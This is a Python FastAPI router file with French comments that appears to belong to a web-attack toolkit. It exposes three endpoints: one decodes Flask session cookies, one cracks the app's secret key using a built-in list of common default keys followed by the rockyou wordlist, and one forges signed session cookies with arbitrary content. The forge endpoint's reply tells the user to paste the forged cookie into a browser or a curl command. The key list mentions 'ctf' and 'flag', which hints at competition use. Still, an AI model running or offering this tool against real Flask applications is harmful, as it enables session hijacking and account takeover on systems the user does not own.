"""Endpoints web supplémentaires (cookies de session Flask...).

Fichier séparé du gros routeur web_attack pour limiter les conflits en
travail parallèle. Même préfixe `/api/web`, enregistré à côté dans main.py.
"""
from __future__ import annotations

import json

from fastapi import APIRouter, HTTPException
from pydantic import BaseModel

from .. import web_tokens
from ..config import find_rockyou

router = APIRouter(prefix="/api/web", tags=["web"])

# Clés secrètes Flask qui traînent partout (tutoriels, exemples, défauts) --
# testées en premier, avant la grosse wordlist.
_COMMON_FLASK_KEYS = [
    "secret", "secret_key", "SECRET_KEY", "change-me", "changeme", "CHANGEME",
    "your-secret-key", "your_secret_key", "my-secret-key", "dev", "development",
    "flask", "password", "123456", "admin", "test", "supersecret", "super-secret",
    "key", "s3cr3t", "secretkey", "please-change-me", "CHANGE_ME", "not-so-secret",
    "this-is-secret", "default", "insecure", "qwerty", "letmein", "ctf", "flag",
]


class CookieBody(BaseModel):
    cookie: str


@router.post("/flask/decode")
def flask_decode(body: CookieBody):
    """Lit le contenu d'un cookie de session Flask (il n'est pas chiffré)."""
    try:
        return web_tokens.decode_payload(body.cookie)
    except Exception as e:  # noqa: BLE001
        raise HTTPException(400, f"décodage impossible : {e}")


class FlaskCrackBody(BaseModel):
    cookie: str
    wordlist: str | None = None   # chemin absolu, sinon rockyou si trouvé
    max_words: int = 2_000_000


@router.post("/flask/crack")
def flask_crack(body: FlaskCrackBody):
    """Retrouve la clé secrète : clés Flask courantes d'abord, puis la
    wordlist fournie (ou rockyou si disponible)."""
    words = list(_COMMON_FLASK_KEYS)
    wl = body.wordlist or find_rockyou()
    if wl:
        try:
            with open(wl, encoding="utf-8", errors="ignore") as f:
                for i, line in enumerate(f):
                    if i >= body.max_words:
                        break
                    w = line.rstrip("\r\n")
                    if w:
                        words.append(w)
        except OSError as e:
            raise HTTPException(400, f"wordlist illisible : {e}")
    r = web_tokens.crack(body.cookie, words)
    r["wordlist_utilisée"] = wl or "(clés courantes seulement -- aucune rockyou trouvée)"
    return r


class FlaskForgeBody(BaseModel):
    payload: str   # JSON (objet) du contenu de session voulu
    secret: str


@router.post("/flask/forge")
def flask_forge(body: FlaskForgeBody):
    """Fabrique un cookie de session Flask signé avec la clé donnée."""
    try:
        payload = json.loads(body.payload)
    except json.JSONDecodeError as e:
        raise HTTPException(400, f"payload JSON invalide : {e}")
    cookie = web_tokens.sign(payload, body.secret)
    return {"cookie": cookie,
            "verdict": "Mets cette valeur dans le cookie « session » de ton navigateur (ou -b "
                       "\"session=...\" avec curl)."}
